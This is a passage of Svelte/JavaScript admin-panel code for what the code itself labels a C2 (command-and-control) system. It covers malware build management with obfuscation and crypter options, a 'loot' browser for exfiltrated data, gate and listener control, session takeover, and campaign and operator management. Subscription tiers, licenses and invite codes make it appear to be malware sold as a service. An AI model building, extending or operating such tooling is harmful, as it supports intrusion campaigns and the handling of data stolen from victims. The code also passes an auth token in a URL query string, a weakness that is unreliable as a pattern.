    auditPresets = [
      { name, query: auditQuery, user: auditUserFilter, action: auditActionFilter,
        ip: auditIpFilter, since: auditSince, until: auditUntil },
      ...auditPresets.filter(p => p.name !== name),
    ].slice(0, 10)
    saveAuditPresets()
    auditPresetNameInput = ''
    auditPresetSaving = false
  }

  function loadAuditPreset(p) {
    auditQuery = p.query || ''
    auditUserFilter = p.user || ''
    auditActionFilter = p.action || ''
    auditIpFilter = p.ip || ''
    auditSince = p.since || ''
    auditUntil = p.until || ''
    searchAudit()
  }

  function deleteAuditPreset(name) {
    auditPresets = auditPresets.filter(p => p.name !== name)
    saveAuditPresets()
  }

  function auditParams() {
    const p = new URLSearchParams({ limit: '500' })
    if (auditQuery) p.set('q', auditQuery)
    if (auditUserFilter) p.set('user_id', auditUserFilter)
    if (auditActionFilter) p.set('action', auditActionFilter)
    if (auditIpFilter) p.set('ip', auditIpFilter)
    if (auditSince) p.set('since', String(Math.floor(new Date(auditSince).getTime() / 1000)))
    if (auditUntil) p.set('until', String(Math.floor(new Date(auditUntil + 'T23:59:59').getTime() / 1000)))
    return p
  }

  async function searchAudit() {
    auditLoading = true
    auditSearched = true
    try {
      auditResults = await apiJson(`/api/admin/audit?${auditParams()}`)
    } catch { auditResults = [] }
    auditLoading = false
  }

  function exportAudit(fmt) {
    const p = auditParams()
    p.set('fmt', fmt)
    const token = get(authToken)
    const url = `/api/admin/audit/export?${p}${token ? '&token=' + token : ''}`
    window.open(url, '_blank')
  }

  function _dlText(text, filename) {
    const a = document.createElement('a')
    a.href = 'data:text/plain;charset=utf-8,' + encodeURIComponent(text)
    a.download = filename
    a.click()
  }

  function exportAuditCef() {
    const _cefEsc = s => String(s || '').replace(/\\/g, '\\\\').replace(/\|/g, '\\|')
    const _extEsc = s => String(s || '').replace(/=/g, '\\=').replace(/\n/g, ' ')
    const lines = auditResults.map(ev => {
      const act = ev.action || ''
      const sev = (act.includes('fail') || act.includes('delete') || act.includes('kill')) ? 7 : 3
      const ext = [
        `rt=${(ev.created_at || 0) * 1000}`,
        `src=${_extEsc(ev.ip)}`,
        `suser=${_extEsc(ev.username || ev.user_id)}`,
        `cs1=${_extEsc(ev.user_id)}`,
        `cs1Label=userId`,
      ]
      if (ev.detail_json || ev.detail) {
        try {
          const d = typeof ev.detail === 'object' ? ev.detail : JSON.parse(ev.detail_json || '{}')
          ext.push(`msg=${_extEsc(JSON.stringify(d))}`)
        } catch {}
      }
      return `CEF:0|Grevikt|C2|1.0|${_cefEsc(act)}|${_cefEsc(act)}|${sev}|${ext.join(' ')}`
    })
    _dlText(lines.join('\n'), 'audit.cef')
  }

  // Build-policy sub-tab
  let bpTab = localStorage.getItem('grvkt_admin_bp_tab') || 'sessions'

  function switchBpTab(tab, { pushHash = true } = {}) {
    bpTab = tab
    try { localStorage.setItem('grvkt_admin_bp_tab', tab) } catch {}
    if (pushHash && adminSection === 'buildpolicy') window.location.hash = `#/admin/buildpolicy/${tab}`
    if (tab === 'sessions')   { loadAdminSessions(); tick().then(() => { if (leafletMap) leafletMap.invalidateSize(); else initLeafletMap() }) }
    if (tab === 'builds')     { loadBuilds() }
    if (tab === 'infra')      { loadGates(); loadListeners() }
    if (tab === 'campaigns')  { loadCampaigns() }
    if (tab === 'policy')     { loadBuildRules() }
  }

  // Builds overview
  let allBuilds = []
  let buildsLoading = false
  let buildsSelected = new Set()
  let buildsBulkRunning = false
  let buildsFilter = ''
  let buildsModuleFilter = ''
  let buildsOsFilter = ''
  let buildsTransportFilter = ''
  let buildsObfuscFilter = ''
  let buildsTokenFilter = ''
  let buildsPage = 1
  const buildsPageSize = 50
  let expandedBuild = null
  $: buildsPageCount = Math.ceil(allBuilds.length / buildsPageSize) || 1
  $: pagedBuilds = allBuilds.slice((buildsPage - 1) * buildsPageSize, buildsPage * buildsPageSize)
  $: buildsAllPageSelected = pagedBuilds.length > 0 && pagedBuilds.every(b => buildsSelected.has(b.id))
  $: buildsAllSelected = buildsSelected.size === allBuilds.length && allBuilds.length > 0

  async function loadBuilds() {
    buildsPage = 1
    buildsLoading = true
    try {
      const params = new URLSearchParams()
      if (buildsModuleFilter) params.set('module', buildsModuleFilter)
      if (buildsOsFilter) params.set('target_os', buildsOsFilter)
      if (buildsTransportFilter) params.set('transport', buildsTransportFilter)
      if (buildsObfuscFilter) params.set('obfuscation', buildsObfuscFilter)
      if (buildsTokenFilter) params.set('token_status', buildsTokenFilter)
      if (buildsFilter) params.set('q', buildsFilter)
      const qs = params.toString()
      allBuilds = await apiJson(`/api/admin/builds${qs ? '?' + qs : ''}`)
    } catch { allBuilds = [] }
    buildsLoading = false
  }

  async function loadCapabilities() {
    try {
      const data = await apiJson('/api/modules')
      const names = (data.capabilities || []).map(c => c.name).filter(Boolean)
      if (names.length > 0) capabilityModules = names
    } catch { /* keep defaults */ }
  }

  async function revokeBuildToken(buildId) {
    try {
      await apiJson(`/api/admin/builds/${buildId}/revoke_token`, { method: 'POST' })
      await loadBuilds()
    } catch (e) { actionMsg = e.error || 'Failed to revoke token' }
  }

  async function deleteBuild(buildId) {
    if (!await askConfirm({ title: 'Delete Build', message: `Delete build ${buildId.slice(0, 14)}…? This cannot be undone.`, danger: true, confirmLabel: 'DELETE' })) return
    try {
      await apiJson(`/api/builds/${buildId}`, { method: 'DELETE' })
      await loadBuilds()
    } catch (e) { actionMsg = e.error || 'Failed to delete build' }
  }

  async function bulkBuildsAction(action) {
    if (!buildsSelected.size) return
    buildsBulkRunning = true
    const ids = [...buildsSelected]
    try {
      const r = await apiJson('/api/admin/builds/bulk', { method: 'POST', body: { action, ids } })
      actionMsg = `${action}: ${r.succeeded} done${r.failed ? `, ${r.failed} failed` : ''}`
    } catch (e) { actionMsg = e.error || 'Bulk action failed' }
    buildsSelected = new Set()
    buildsBulkRunning = false
    await loadBuilds()
  }

  // Loot overview
  let lootData = null
  let lootLoading = false
  let lootFilter = ''
  let lootTypeFilter = ''
  let lootSelected = new Set()
  let lootBulkRunning = false

  async function loadLoot() {
    lootLoading = true
    try {
      const params = new URLSearchParams({ limit: '500' })
      if (lootTypeFilter) params.set('type', lootTypeFilter)
      lootData = await apiJson(`/api/admin/loot?${params}`)
    } catch { lootData = null }
    lootLoading = false
  }

  async function deleteLootFile(relPath) {
    try {
      await apiJson(`/api/admin/loot/file?rel_path=${encodeURIComponent(relPath)}`, { method: 'DELETE' })
      await loadLoot()
    } catch (e) { actionMsg = e.error || 'Failed to delete file' }
  }

  async function bulkLootDelete() {
    if (!lootSelected.size) return
    lootBulkRunning = true
    const paths = [...lootSelected]
    for (const p of paths) {
      try { await apiJson(`/api/admin/loot/file?rel_path=${encodeURIComponent(p)}`, { method: 'DELETE' }) } catch {}
    }
    lootSelected = new Set()
    lootBulkRunning = false
    await loadLoot()
  }

  // Gate control
  let allGates = []
  let gatesLoading = false
  let expandedGate = null
  let gateDetail = {}
  let gateDetailLoading = false

  async function loadGateDetail(gid) {
    if (expandedGate === gid) { expandedGate = null; return }
    expandedGate = gid
    if (gateDetail[gid]) return
    gateDetailLoading = true
    try {
      const d = await apiJson(`/api/admin/gates/${gid}`)
      gateDetail = { ...gateDetail, [gid]: d }
    } catch(e) {
      gateDetail = { ...gateDetail, [gid]: { error: e.error || 'Failed to load' } }
    } finally {
      gateDetailLoading = false
    }
  }

  async function loadGates() {
    gatesLoading = true
    try { allGates = await apiJson('/api/admin/gates') } catch { allGates = [] }
    gatesLoading = false
  }

  async function revokeGate(gateId) {
    if (!await askConfirm({ title: 'Revoke Gate', message: `Revoke gate ${gateId.substring(0,12)}…? The gate will lose auth permanently.`, danger: true, confirmLabel: 'REVOKE' })) return
    try {
      await apiJson(`/api/admin/gates/${gateId}/revoke`, { method: 'POST' })
      actionMsg = `Gate ${gateId.substring(0,12)}… revoked`
      loadGates()
    } catch (e) { actionMsg = `Error: ${e.message}` }
  }

  async function killGate(gateId) {
    if (!await askConfirm({ title: 'Kill Gate', message: `Queue shutdown for gate ${gateId.substring(0,12)}…?`, danger: true, confirmLabel: 'KILL' })) return
    try {
      await apiJson(`/api/admin/gates/${gateId}/kill`, { method: 'POST' })
      actionMsg = `Shutdown queued for gate ${gateId.substring(0,12)}…`
    } catch (e) { actionMsg = `Error: ${e.message}` }
  }

  // Campaign oversight
  let allCampaigns = []
  let campaignsLoading = false
  let campaignExpanded = null
  let campaignStats = {}
  let campaignStatsLoading = new Set()
  let campaignAddUser = ''
  let campaignAddRole = 'operator'

  async function expandCampaign(cid) {
    if (campaignExpanded === cid) { campaignExpanded = null; return }
    campaignExpanded = cid
    if (campaignStats[cid] || campaignStatsLoading.has(cid)) return
    campaignStatsLoading = new Set([...campaignStatsLoading, cid])
    try {
      const s = await apiJson(`/api/admin/campaigns/${cid}/stats`)
      campaignStats = { ...campaignStats, [cid]: s }
    } catch(e) {
      campaignStats = { ...campaignStats, [cid]: { error: e.error || 'Failed' } }
    } finally {
      campaignStatsLoading.delete(cid)
      campaignStatsLoading = new Set(campaignStatsLoading)
    }
  }

  function exportCampaignReport(c) {
    const st = campaignStats[c.id] || {}
    const report = {
      id: c.id, name: c.name, status: c.status,
      created_by: c.creator_username, created_at: c.created_at,
      description: c.description || '',
      members: c.members,
      stats: st,
      exported_at: Math.floor(Date.now() / 1000),
    }
    _dlText(JSON.stringify(report, null, 2), `campaign_${c.name.replace(/\s+/g,'_')}.json`)
  }

  async function loadCampaigns() {
    campaignsLoading = true
    try { allCampaigns = await apiJson('/api/admin/campaigns') } catch { allCampaigns = [] }
    campaignsLoading = false
  }

  async function setCampaignStatus(campaignId, status) {
    try {
      await apiJson(`/api/admin/campaigns/${campaignId}/status`, { method: 'POST', body: { status } })
      await loadCampaigns()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function addCampaignMember(campaignId) {
    if (!campaignAddUser) return
    try {
      await apiJson(`/api/admin/campaigns/${campaignId}/members`, {
        method: 'POST', body: { user_id: campaignAddUser, role: campaignAddRole }
      })
      campaignAddUser = ''
      await loadCampaigns()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function removeCampaignMember(campaignId, userId) {
    try {
      await apiJson(`/api/admin/campaigns/${campaignId}/members/${userId}`, { method: 'DELETE' })
      await loadCampaigns()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  // Build policy rules
  const BP_FIELDS = ['target_os','transport','arch','format','loader_type','pe_crypter','api_hashing','ollvm','vm_protect','kill_date','sleep']
  const BP_OPS = [{v:'eq',l:'='},{v:'ne',l:'≠'},{v:'contains',l:'contains'},{v:'is_null',l:'is empty'},{v:'is_not_null',l:'is set'}]
  const BP_TIERS = ['starter','basic','pro','elite']

  let buildRules = []
  let buildRulesLoading = false
  let brNewName = ''
  let brNewAction = 'block'
  let brNewMsg = ''
  let brNewTiers = []
  let brNewConds = [{field:'target_os', op:'eq', value:''}]
  let brSaving = false
  let brTestResults = null

  async function loadBuildRules() {
    buildRulesLoading = true
    try { buildRules = await apiJson('/api/admin/build-rules') }
    catch(e) { actionMsg = e.error || 'Failed to load rules' }
    finally { buildRulesLoading = false }
  }

  async function saveBuildRule() {
    if (!brNewName.trim() || brNewConds.some(c => !c.field)) return
    brSaving = true
    try {
      const r = await apiJson('/api/admin/build-rules', { method: 'POST', body: JSON.stringify({
        name: brNewName, conditions: brNewConds, action: brNewAction,
        tiers: brNewTiers, msg: brNewMsg
      }) })
      buildRules = [...buildRules, r]
      brNewName = ''; brNewMsg = ''; brNewConds = [{field:'target_os',op:'eq',value:''}]; brNewTiers = []
    } catch(e) { actionMsg = e.error || 'Failed to save' }
    finally { brSaving = false }
  }

  async function deleteBuildRule(id) {
    try {
      await apiJson(`/api/admin/build-rules/${id}`, { method: 'DELETE' })
      buildRules = buildRules.filter(r => r.id !== id)
      if (brTestResults?.rule_id === id) brTestResults = null
    } catch(e) { actionMsg = e.error || 'Failed' }
  }

  async function toggleBuildRule(rule) {
    try {
      await apiJson(`/api/admin/build-rules/${rule.id}`, { method: 'PATCH', body: JSON.stringify({ enabled: !rule.enabled }) })
      buildRules = buildRules.map(r => r.id === rule.id ? {...r, enabled: !rule.enabled} : r)
    } catch(e) { actionMsg = e.error || 'Failed' }
  }

  function testBuildRule(rule) {
    const sample = allBuilds.slice(0, 20)
    const hits = sample.filter(b => {
      const flat = {
        target_os: b.target_os || '', transport: b.transport || '',
        arch: b.arch || '', format: b.format || '',
        loader_type: '', pe_crypter: String(!!b.obfuscation?.pe_crypter),
        api_hashing: String(!!b.obfuscation?.api_hashing),
        ollvm: String(!!b.obfuscation?.ollvm),
        vm_protect: String(!!b.obfuscation?.vm_protect),
        kill_date: '', sleep: String(b.sleep || ''),
      }
      return (rule.conditions || []).every(cond => {
        const actual = flat[cond.field] || ''
        if (cond.op === 'eq') return actual === cond.value
        if (cond.op === 'ne') return actual !== cond.value
        if (cond.op === 'contains') return actual.toLowerCase().includes(cond.value.toLowerCase())
        if (cond.op === 'is_null') return actual === '' || actual === 'false'
        if (cond.op === 'is_not_null') return actual !== '' && actual !== 'false'
        return true
      })
    })
    brTestResults = { rule_id: rule.id, hits, total: sample.length }
  }

  // Invites
  let allInvites = []
  let invitesLoading = false
  let invitesSelected = new Set()
  let invitesBulkRunning = false
  let invTier = 'basic'
  let invTemplate = ''
  let invRole = 'user'
  let invMaxUses = 1
  let invExpiresDays = ''
  let invCode = ''

  async function loadInvites() {
    invitesLoading = true
    try { allInvites = await apiJson('/api/admin/invites') } catch { allInvites = [] }
    invitesLoading = false
  }

  async function createInvite() {
    try {
      const body = { tier: invTier, template: invTemplate, role: invRole, max_uses: invMaxUses }
      if (invCode.trim()) body.code = invCode.trim()
      if (invExpiresDays) body.expires_days = parseInt(invExpiresDays)
      await apiJson('/api/admin/invites', { method: 'POST', body })
      invCode = ''; invExpiresDays = ''; invMaxUses = 1; invTemplate = ''
      await loadInvites()
    } catch (e) { actionMsg = e.error || 'Failed to create invite' }
  }

  async function revokeInvite(id) {
    try {
      await apiJson(`/api/admin/invites/${id}`, { method: 'DELETE' })
      await loadInvites()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function deleteInvite(id) {
    try {
      await apiJson(`/api/admin/invites/${id}/permanent`, { method: 'DELETE' })
      await loadInvites()
    } catch (e) { actionMsg = e.error || 'Failed to delete invite' }
  }

  async function bulkInvitesAction(action) {
    if (!invitesSelected.size) return
    invitesBulkRunning = true
    const ids = [...invitesSelected]
    for (const id of ids) {
      try {
        if (action === 'revoke') await apiJson(`/api/admin/invites/${id}`, { method: 'DELETE' })
        else if (action === 'delete') await apiJson(`/api/admin/invites/${id}/permanent`, { method: 'DELETE' })
      } catch {}
    }
    invitesSelected = new Set()
    invitesBulkRunning = false
    await loadInvites()
  }

  function copyInviteUrl(code) {
    navigator.clipboard.writeText(inviteUrl(code))
    actionMsg = 'Invite URL copied'
  }

  // Webhooks
  // Alert rules
  let alertRules = []
  let alertRulesLoading = false
  let arName = ''
  let arEventType = ''
  let arField = ''
  let arOperator = 'eq'
  let arValue = ''
  let arWebhookId = ''
  let arConditionEnabled = false
  let arTestResults = {}

  const AR_OPERATORS = [
    { v: 'eq', l: 'equals' }, { v: 'ne', l: 'not equals' },
    { v: 'contains', l: 'contains' }, { v: 'starts_with', l: 'starts with' },
    { v: 'gt', l: '>' }, { v: 'lt', l: '<' },
  ]

  async function loadAlertRules() {
    alertRulesLoading = true
    try { alertRules = await apiJson('/api/admin/alert-rules') } catch { alertRules = [] }
    alertRulesLoading = false
  }

  async function createAlertRule() {
    if (!arName.trim() || !arEventType) return
    try {
      const body = { name: arName.trim(), event_type: arEventType }
      if (arConditionEnabled && arField.trim() && arOperator) {
        body.field = arField.trim()
        body.operator = arOperator
        body.value = arValue
      }
      if (arWebhookId) body.webhook_id = arWebhookId
      await apiJson('/api/admin/alert-rules', { method: 'POST', body })
      arName = ''; arField = ''; arValue = ''; arWebhookId = ''; arConditionEnabled = false
      await loadAlertRules()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function toggleAlertRule(rule) {
    try {
      await apiJson(`/api/admin/alert-rules/${rule.id}`, { method: 'PATCH', body: { enabled: rule.enabled ? 0 : 1 } })
      await loadAlertRules()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function deleteAlertRule(id) {
    if (!await askConfirm({ title: 'Delete Alert Rule', message: 'Delete this alert rule?', danger: true })) return
    try {
      await apiJson(`/api/admin/alert-rules/${id}`, { method: 'DELETE' })
      await loadAlertRules()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function testAlertRule(id) {
    arTestResults = { ...arTestResults, [id]: 'testing…' }
    try {
      const r = await apiJson(`/api/admin/alert-rules/${id}/test`, { method: 'POST' })
      arTestResults = { ...arTestResults, [id]: r.ok ? `✓ ${r.message}` : `✗ ${r.message}` }
    } catch (e) { arTestResults = { ...arTestResults, [id]: `✗ ${e.error || 'Failed'}` } }
  }

  let webhooks = []
  let webhooksLoading = false
  let whLogs = {}          // webhook_id → array of log entries
  let whLogsOpen = new Set()

  async function loadWebhookLog(id) {
    try {
      const entries = await apiJson(`/api/admin/webhooks/${id}/log?limit=20`)
      whLogs = { ...whLogs, [id]: entries }
    } catch { whLogs = { ...whLogs, [id]: [] } }
  }

  function toggleWhLog(id) {
    if (whLogsOpen.has(id)) { whLogsOpen.delete(id) } else { whLogsOpen.add(id); loadWebhookLog(id) }
    whLogsOpen = whLogsOpen
  }

  let whType = 'webhook_discord'
  let whDiscordUrl = ''
  let whTgToken = ''
  let whTgChatId = ''
  let whHttpUrl = ''
  let whHttpSecret = ''
  let whHttpHeaders = ''
  let whEvents = []

  const WEBHOOK_EVENTS = [
    // User lifecycle
    'new_user', 'user_deleted', 'role_changed', 'user_suspended',
    // License
    'license_created', 'license_expiring', 'license_revoked',
    // Build
    'new_build', 'build_deleted',
    // Session
    'session_connect', 'new_country_session', 'session_killed',
    'session_takeover', 'session_released',
    // Gate
    'gate_revoked',
    // Admin ops
    'backup_created', 'server_config_changed', 'announcement_created',
    'invite_used', 'emergency_kill',
  ]

  async function loadWebhooks() {
    webhooksLoading = true
    try { webhooks = await apiJson('/api/admin/webhooks') } catch { webhooks = [] }
    webhooksLoading = false
  }

  async function createWebhook() {
    try {
      const config = { events: whEvents.length ? whEvents : [] }
      if (whType === 'webhook_discord') {
        if (!whDiscordUrl.trim()) { actionMsg = 'Discord webhook URL required'; return }
        config.url = whDiscordUrl.trim()
      } else if (whType === 'webhook_telegram') {
        if (!whTgToken.trim() || !whTgChatId.trim()) { actionMsg = 'Bot token and chat ID required'; return }
        config.bot_token = whTgToken.trim()
        config.chat_id = whTgChatId.trim()
      } else if (whType === 'webhook_http') {
        if (!whHttpUrl.trim()) { actionMsg = 'URL required'; return }
        config.url = whHttpUrl.trim()
        if (whHttpSecret.trim()) config.secret = whHttpSecret.trim()
        if (whHttpHeaders.trim()) {
          try {
            config.headers = JSON.parse(whHttpHeaders.trim())
          } catch { actionMsg = 'Headers must be valid JSON object'; return }
        }
      }
      await apiJson('/api/admin/webhooks', { method: 'POST', body: { type: whType, config } })
      whDiscordUrl = ''; whTgToken = ''; whTgChatId = ''
      whHttpUrl = ''; whHttpSecret = ''; whHttpHeaders = ''; whEvents = []
      await loadWebhooks()
      actionMsg = 'Webhook created'
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function deleteWebhook(id) {
    if (!await askConfirm({ title: 'Delete Webhook', message: 'Delete this webhook?', danger: true })) return
    try {
      await apiJson(`/api/admin/webhooks/${id}`, { method: 'DELETE' })
      await loadWebhooks()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function toggleWebhook(id, enabled) {
    try {
      await apiJson(`/api/admin/webhooks/${id}`, { method: 'PUT', body: { enabled } })
      await loadWebhooks()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function testWebhook(id) {
    try {
      await apiJson(`/api/admin/webhooks/${id}/test`, { method: 'POST' })
      actionMsg = 'Test notification sent'
    } catch (e) { actionMsg = e.error || 'Test failed' }
  }

  // User Groups
  let groups = []
  let groupsLoading = false
  let grpName = ''
  let grpDesc = ''
  let grpAddUserId = ''
  let grpExpandedId = null

  async function loadGroups() {
    groupsLoading = true
    try { groups = await apiJson('/api/admin/groups') } catch { groups = [] }
    groupsLoading = false
  }

  async function createGroup() {
    if (!grpName.trim()) { actionMsg = 'Group name required'; return }
    try {
      await apiJson('/api/admin/groups', { method: 'POST', body: { name: grpName.trim(), description: grpDesc } })
      grpName = ''; grpDesc = ''
      await loadGroups()
      actionMsg = 'Group created'
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function deleteGroup(id) {
    if (!await askConfirm({ title: 'Delete Group', message: 'Delete this group?', danger: true })) return
    try {
      await apiJson(`/api/admin/groups/${id}`, { method: 'DELETE' })
      if (grpExpandedId === id) grpExpandedId = null
      await loadGroups()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function addGroupMember(groupId) {
    if (!grpAddUserId) return
    try {
      await apiJson(`/api/admin/groups/${groupId}/members`, { method: 'POST', body: { user_id: grpAddUserId } })
      grpAddUserId = ''
      await loadGroups()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function removeGroupMember(groupId, userId) {
    try {
      await apiJson(`/api/admin/groups/${groupId}/members/${userId}`, { method: 'DELETE' })
      await loadGroups()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  // Backups
  let backups = []
  let backupsLoading = false
  let backupCreating = false
  let fullBackupCreating = false
  let restoreTarget = null

  async function loadBackups() {
    backupsLoading = true
    try { backups = await apiJson('/api/admin/backups') } catch { backups = [] }
    backupsLoading = false
  }

  let verifyResults = {}   // filename → { loading, valid, tables, msg }

  async function verifyBackup(filename) {
    verifyResults = { ...verifyResults, [filename]: { loading: true } }
    try {
      const r = await apiJson(`/api/admin/backups/${encodeURIComponent(filename)}/verify`, { method: 'POST' })
      verifyResults = { ...verifyResults, [filename]: { loading: false, ...r } }
    } catch (e) {
      verifyResults = { ...verifyResults, [filename]: { loading: false, valid: false, msg: e.error || 'Request failed' } }
    }
  }

  // ── Backup schedule ──
  let schedCron = '0 3 * * *'
  let schedEnabled = false
  let schedType = 'db'
  let schedLastRun = 0
  let schedNextRun = null
  let schedLoading = false
  let schedMsg = ''

  // ── Backup retention ──
  let retKeepCount = 30
  let retMaxAgeDays = 0
  let retLoading = false
  let retMsg = ''
  let retRunning = false
  let retRunMsg = ''

  // ── Remote backup destination ──
  let remoteType    = 'none'
  let remoteEnabled = false
  // S3
  let remS3Bucket    = ''
  let remS3Region    = ''
  let remS3Prefix    = ''
  let remS3AccessKey = ''
  let remS3SecretKey = ''
  // B2
  let remB2Bucket   = ''
  let remB2Endpoint = ''
  let remB2KeyId    = ''
  let remB2AppKey   = ''
  // SFTP
  let remSftpHost    = ''
  let remSftpPort    = 22
  let remSftpUser    = ''
  let remSftpPass    = ''
  let remSftpPath    = '/backups'
  // shared prefix (S3/B2)
  let remPrefix      = ''
  let remoteLoading  = false
  let remoteMsg      = ''
  let remoteTestMsg  = ''
  let remoteTesting  = false

  const CRON_PRESETS = [
    { label: 'DAILY 3AM',  cron: '0 3 * * *' },
    { label: 'EVERY 6H',   cron: '0 */6 * * *' },
    { label: 'WEEKLY SUN', cron: '0 3 * * 0' },
  ]

  async function loadBackupSchedule() {
    schedLoading = true
    try {
      const r = await apiJson('/api/admin/backup-schedule')
      schedEnabled = r.enabled
      schedCron    = r.cron
      schedType    = r.type
      schedLastRun = r.last_run || 0
      schedNextRun = r.next_run || null
    } catch {}
    schedLoading = false
  }

  async function saveBackupSchedule() {
    schedMsg = ''
    try {
      await apiJson('/api/admin/backup-schedule', {
        method: 'POST',
        body: JSON.stringify({ enabled: schedEnabled, cron: schedCron, type: schedType }),
      })
      await loadBackupSchedule()
      schedMsg = 'Saved'
    } catch (e) { schedMsg = e.error || 'Save failed' }
  }

  async function loadBackupRetention() {
    retLoading = true
    try {
      const r = await apiJson('/api/admin/backup-retention')
      retKeepCount   = r.keep_count
      retMaxAgeDays  = r.max_age_days
    } catch {}
    retLoading = false
  }

  async function saveBackupRetention() {
    retMsg = ''
    try {
      await apiJson('/api/admin/backup-retention', {
        method: 'POST',
        body: JSON.stringify({ keep_count: retKeepCount, max_age_days: retMaxAgeDays }),
      })
      retMsg = 'Saved'
    } catch (e) { retMsg = e.error || 'Save failed' }
  }

  async function runBackupRetention() {
    retRunMsg = ''
    retRunning = true
    try {
      const r = await apiJson('/api/admin/backup-retention/run', { method: 'POST' })
      retRunMsg = `Pruned ${r.pruned} backup${r.pruned === 1 ? '' : 's'}`
      await loadBackups()
    } catch (e) { retRunMsg = e.error || 'Failed' }
    retRunning = false
  }

  function _applyRemoteConfig(r) {
    remoteType    = r.type    || 'none'
    remoteEnabled = !!r.enabled
    remS3Bucket    = r.bucket      || ''
    remS3Region    = r.region      || ''
    remS3Prefix    = r.prefix      || ''
    remS3AccessKey = r.access_key  || ''
    remS3SecretKey = r.secret_key  || ''
    remB2Bucket    = r.b2_bucket   || ''
    remB2Endpoint  = r.b2_endpoint || ''
    remB2KeyId     = r.key_id      || ''
    remB2AppKey    = r.app_key     || ''
    remSftpHost    = r.host        || ''
    remSftpPort    = r.port        || 22
    remSftpUser    = r.username    || ''
    remSftpPass    = r.password    || ''
    remSftpPath    = r.remote_path || '/backups'
    remPrefix      = r.prefix      || ''
  }

  async function loadBackupRemote() {
    remoteLoading = true
    try { _applyRemoteConfig(await apiJson('/api/admin/backup-remote')) } catch {}
    remoteLoading = false
  }

  async function saveBackupRemote() {
    remoteMsg = ''
    const body = { type: remoteType, enabled: remoteEnabled }
    if (remoteType === 's3') {
      Object.assign(body, { bucket: remS3Bucket, region: remS3Region, prefix: remS3Prefix, access_key: remS3AccessKey, secret_key: remS3SecretKey })
    } else if (remoteType === 'b2') {
      Object.assign(body, { b2_bucket: remB2Bucket, b2_endpoint: remB2Endpoint, key_id: remB2KeyId, app_key: remB2AppKey, prefix: remPrefix })
    } else if (remoteType === 'sftp') {
      Object.assign(body, { host: remSftpHost, port: remSftpPort, username: remSftpUser, password: remSftpPass, remote_path: remSftpPath })
    }
    try {
      const r = await apiJson('/api/admin/backup-remote', { method: 'POST', body: JSON.stringify(body) })
      _applyRemoteConfig(r)
      remoteMsg = 'Saved'
    } catch (e) { remoteMsg = e.error || 'Save failed' }
  }

  async function testBackupRemote() {
    remoteTestMsg = ''
    remoteTesting = true
    try {
      const r = await apiJson('/api/admin/backup-remote/test', { method: 'POST' })
      remoteTestMsg = (r.ok ? '✓ ' : '✗ ') + r.msg
    } catch (e) { remoteTestMsg = '✗ ' + (e.error || 'Test failed') }
    remoteTesting = false
  }

  async function createBackup() {
    backupCreating = true
    try {
      await apiJson('/api/admin/backups', { method: 'POST' })
      await loadBackups()
      actionMsg = 'Backup created'
    } catch (e) { actionMsg = e.error || 'Failed' }
    backupCreating = false
  }

  async function createFullBackup() {
    if (!await askConfirm({ title: 'Create Full Backup', message: 'Create a full backup? This includes all exfil data, payload files, and compiled builds. It may take a while and produce a large file.' })) return
    fullBackupCreating = true
    try {
      await apiJson('/api/admin/backups/full', { method: 'POST' })
      await loadBackups()
      actionMsg = 'Full backup created'
    } catch (e) { actionMsg = e.error || 'Full backup failed' }
    fullBackupCreating = false
  }

  async function deleteBackup(filename) {
    if (!await askConfirm({ title: 'Delete Backup', message: `Delete backup ${filename}?`, danger: true })) return
    try {
      await apiJson(`/api/admin/backups/${filename}`, { method: 'DELETE' })
      await loadBackups()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function restoreBackup(filename) {
    const isFull = filename.startsWith('grevikt_full_')
    const msg = isFull
      ? `RESTORE ALL DATA from ${filename}?\n\nThis will replace the database AND overwrite all exfil, payload, and build output directories with backup contents. This cannot be undone.`
      : `RESTORE database from ${filename}? This will replace the current database. A pre-restore copy is saved automatically.`
    if (!await askConfirm({ title: 'Restore Backup', message: msg, danger: true, confirmLabel: 'RESTORE' })) return
    try {
      const res = await apiJson(`/api/admin/backups/restore/${filename}`, { method: 'POST' })
      actionMsg = res.message || 'Restored'
      await loadBackups()
    } catch (e) { actionMsg = e.error || 'Restore failed' }
  }

  async function downloadBackup(filename) {
    try {
      await fetchDownload(`/api/admin/backups/${filename}/download`, filename)
    } catch (e) { actionMsg = 'Download failed' }
  }

  async function uploadBackup() {
    const input = document.createElement('input')
    input.type = 'file'
    input.accept = '.zip'
    input.onchange = async () => {
      const file = input.files[0]
      if (!file) return
      try {
        const buf = await file.arrayBuffer()
        const res = await fetch('/api/admin/backups/upload', {
          method: 'POST',
          body: buf
        })
        const data = await res.json()
        if (!res.ok) throw data
        actionMsg = `Uploaded ${data.filename}`
        await loadBackups()
      } catch (e) { actionMsg = e.error || 'Upload failed' }
    }
    input.click()
  }

  // Spokes
  let spokesList = []
  let spokesLoading = false
  let spokesExpanded = new Set()
  const lastSpokeStatuses = new Map()

  function toggleSpokeExpand(id) {
    if (spokesExpanded.has(id)) { spokesExpanded.delete(id) } else { spokesExpanded.add(id) }
    spokesExpanded = spokesExpanded
  }

  async function loadSpokes() {
    spokesLoading = true
    try {
      const fresh = await apiJson('/api/spokes')
      for (const sp of fresh) {
        const prev = lastSpokeStatuses.get(sp.id)
        if (prev === 'online' && sp.status !== 'online') {
          addToast(`Spoke offline: ${sp.id}`, 'warn')
        }
        lastSpokeStatuses.set(sp.id, sp.status)
      }
      spokesList = fresh
    } catch { spokesList = [] }
    spokesLoading = false
  }

  // ── Spoke registration wizard ──
  let wizOpen    = false
  let wizStep    = 1
  let wizUrl     = ''
  let wizLabel   = ''
  let wizLoading = false
  let wizError   = ''
  let wizResult  = null

  function openWizard() { wizOpen = true; wizStep = 1; wizUrl = ''; wizLabel = ''; wizError = ''; wizResult = null }
